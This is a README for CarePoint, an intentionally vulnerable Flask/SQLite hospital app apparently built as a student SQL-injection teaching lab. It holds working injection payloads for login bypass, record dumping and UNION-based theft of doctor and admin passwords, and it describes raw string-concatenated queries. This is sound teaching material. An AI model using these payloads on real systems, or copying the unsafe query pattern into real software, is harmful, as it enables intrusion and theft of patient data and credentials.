# CarePoint - Hospital SQL Injection Lab

**Author: Shiva Khan | TY B.Sc. Computer Science**

CarePoint is a fictional hospital management system built with
**Python Flask + SQLite** that keeps patient, pharmacy and lab records.
Every database query is written with **raw SQL string concatenation** - no
prepared statements, no escaping. It is a safe, self-contained laboratory
for teaching **SQL Injection** in a healthcare context.

> WARNING: intentionally vulnerable. Classroom / controlled lab use ONLY.

## Demo accounts

**Doctor** (any of these, all password `medic123`):

| Username  | Name             | Specialization   |
|-----------|------------------|------------------|
| `drrao`   | Dr. Anil Rao     | Cardiology       |
| `drsinha` | Dr. Priya Sinha  | Neurology        |
| `drpatil` | Dr. Sumit Patil  | Orthopaedics     |
| `drjoshi` | Dr. Neha Joshi   | Paediatrics      |

**Admin**:

| Username     | Password   | Role                  |
|--------------|------------|-----------------------|
| `hospadmin`  | `care@2026`| Hospital Administrator|
| `pharmhead`  | `pharma123`| Pharmacy Head         |
| `labsuper`   | `lab@2026` | Lab Supervisor        |

## Vulnerable entry points

| Page           | Route       | What is injected              |
|----------------|-------------|-------------------------------|
| Patient lookup | `/patients` | `patients.patient_id = '<input>'` |
| Pharmacy search| `/pharmacy` | `medicines.name LIKE '%<input>%'` |
| Lab report     | `/lab`      | `lab_reports.report_code = '<input>'` |
| Doctor login   | `/login`    | `doctors.username = '<input>'` |
| Admin login    | `/admin`    | `admins.username = '<input>'`  |

## SQL Injection demos

**1. Bypass doctor login** (`/login`, any password):

```
drrao' OR '1'='1' --
' OR '1'='1' --
```

**2. List every admitted patient** (`/patients`):

```
' OR '1'='1' --
```

**3. Dump doctor passwords via the pharmacy search** (`/pharmacy`) - the
medicines table has 7 columns, so a 7-column `UNION` works:

```
' UNION SELECT id, username, password, full_name, 0, phone, username FROM doctors --
```

The medicine table now shows doctor usernames in the Medicine column and
their plaintext passwords in the Generic Name column.

**4. Read every lab report** (`/lab`):

```
' OR '1'='1' --
```

**5. Enumerate admins via lab lookup** (`/lab`) - lab_reports has 8 columns:

```
' UNION SELECT id, username, password, full_name, role, role, role, role FROM admins --
```

The report shows admin usernames in the Report Code field and their plaintext
passwords in the Patient ID field.

## Run locally

```bash
pip install -r requirements.txt
python app.py
# http://127.0.0.1:5000
```

The SQLite database is created and seeded automatically from
`database/shiva-khan.sql` on startup. Delete `database.db` and restart to reset.

## Vercel deployment

Vercel auto-detects Flask from `requirements.txt` + root `app.py`. No
`vercel.json` needed. On Vercel the DB lives in `/tmp` and is re-seeded per
cold start (see `database.py`).
